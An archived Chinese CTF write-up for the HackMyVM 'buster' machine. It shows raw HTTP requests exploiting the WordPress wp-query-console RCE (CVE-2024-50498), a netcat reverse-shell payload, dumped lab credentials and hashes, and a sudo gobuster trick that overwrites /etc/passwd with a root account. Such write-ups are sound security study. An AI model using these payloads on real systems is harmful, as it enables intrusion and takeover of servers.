---
title: HMV buster
author: zsm
blog_name: Zsm's blog
blog_url: https://www.zhuangsanmeng.xyz/
source_url: https://www.zhuangsanmeng.xyz/posts/hmv_buster
published_at: '2025-02-16'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- zsm
- CTF
- Crypto
- 密码学
- Web安全
- 渗透测试
- writeup
- 开发笔记
- HMV
summary: HMV buster wp
license: 版权归原作者所有
content_hash: sha256:a96a133e28ff0bb31c2c2af00a0f3d40d55de6b681ac310db3f68346d460bce4
---

> **原文标题**：HMV buster
> **作者 / 博客**：zsm（[Zsm's blog](https://www.zhuangsanmeng.xyz/)）
> **原文链接**：<https://www.zhuangsanmeng.xyz/posts/hmv_buster>
> **发布日期**：2025-02-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

HMV buster

2025-02-16

[渗透](/archive/?category=%E6%B8%97%E9%80%8F)

/

 [HMV](/archive/?tag=HMV)

449 字

2 分钟

## buster

### 靶场链接

<https://hackmyvm.eu/machines/machine.php?vm=buster>

### 日常扫描

扫出来80端口，打开发现是wordpress
wpscan扫出来两个用户，继续扫描

### 反弹shell

wpscan —api-token —url <http://192.168.64.20/> -e u,ap —plugins-detection aggressive

扫出来漏洞插件wp-query-console，CVE-2024-50498
poc

```
POST /wp-json/wqc/v1/query HTTP/1.1Host: kubernetes.docker.internalUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0Accept: */*Accept-Language: en-US,en;q=0.5Accept-Encoding: gzip, deflate, brReferer: http://kubernetes.docker.internal/wp-admin/admin.php?page=wp-query-consoleContent-Type: application/jsonContent-Length: 45Origin: http://kubernetes.docker.internalConnection: keep-alivePriority: u=0
{"queryArgs":"phpinfo();","queryType":"post"}
```

改成josn格式，bp发过去

看一下被禁用的

> disable_functionspassthru,exec,system,popen,chroot,scandir,chgrp,chown,escapeshpassthru,exec,system,popen,chroot,scandir,chgrp,chown,escapesh

shell_exec可以试试

```
POST /wp-json/wqc/v1/query HTTP/1.1Host: 192.168.64.20Upgrade-Insecure-Requests: 1User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.5938.132 Safari/537.36Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7Accept-Encoding: gzip, deflate, brAccept-Language: zh-CN,zh;q=0.9Connection: closeContent-Type: application/jsonContent-Length: 83
{"queryArgs":"shell_exec('nc -e /bin/bash 192.168.64.3 4444');","queryType":"post"}
```

本地成功拿到shell，开始提权

### 提权

/usr/bin/script -qc /bin/bash /dev/null交互式终端
wp-config.php看看账号密码

```
// ** Database settings - You can get this info from your web host ** ///** The name of the database for WordPress */define( 'DB_NAME', 'wordpress' );
/** Database username */define( 'DB_USER', 'll104567' );
/** Database password */define( 'DB_PASSWORD', 'thehandsomeguy' );
/** Database hostname */define( 'DB_HOST', 'localhost' );
```

查数据库，得到密码
ta0 - PPPBDDc71nM67DbOVN/U50WFGII6EF6.r.
welcome - PPPBtP9ZghJTwDfSn1gKKc.k3mq4Vo.Ko/

爆出来welcome的密码，104567，ta0的爆了好久没出来

ssh上去之后发现sudo -l发现gobuster可以sudo无密码执行，这个就是提权点
传个pspy上去看看运行的东西，发现/opt/.test.sh在后台运行，利用这个提权，但是不会（）。
看了佬的wp，有一个gobuster的通杀提权方法？

Terminal window

```shellsession
perl -e 'print crypt("1","aa")'
cat a.pyfrom flask import Flask, Response
app = Flask(__name__)
@app.route('/', defaults={'path': ''})@app.route('/<path:path>')def catch_all(path):    if len(path) == 36:        return Response(status=404)    else:        return Response(status=200)
if __name__ == '__main__':    app.run(host="0.0.0.0", port=80)
python a.py * Serving Flask app 'a' * Debug mode: offWARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead. * Running on all addresses (0.0.0.0) * Running on http://127.0.0.1:80 * Running on http://192.168.64.3:80Press CTRL+C to quit
#靶机echo 'aaa:aacFCuAIHhrCM:0:0:x:/root:/bin/bash' > aaasudo /usr/bin/gobuster -w aaa -u http://192.168.64.3 -n -q -o /etc/passwdcat /etc/passwdsu - /aaa
```

然后就提权成功了

HMV buster

<https://www.zhuangsanmeng.xyz/posts/hmv_buster/>

作者

zsm

发布于

2025-02-16

许可协议

MIT

部分信息可能已经过时

[HMV VivifyTech](/posts/hmv_vivifytech/) [HMV Icecream](/posts/hmv_icecream/)

[豫ICP备2024048128号-1](https://beian.miit.gov.cn/)

NORMAL | © 2026 zsm |     main

utf-8 | astro  | [RSS](/rss/) [Atom](/atom/) [Sitemap](/sitemap-index.xml)
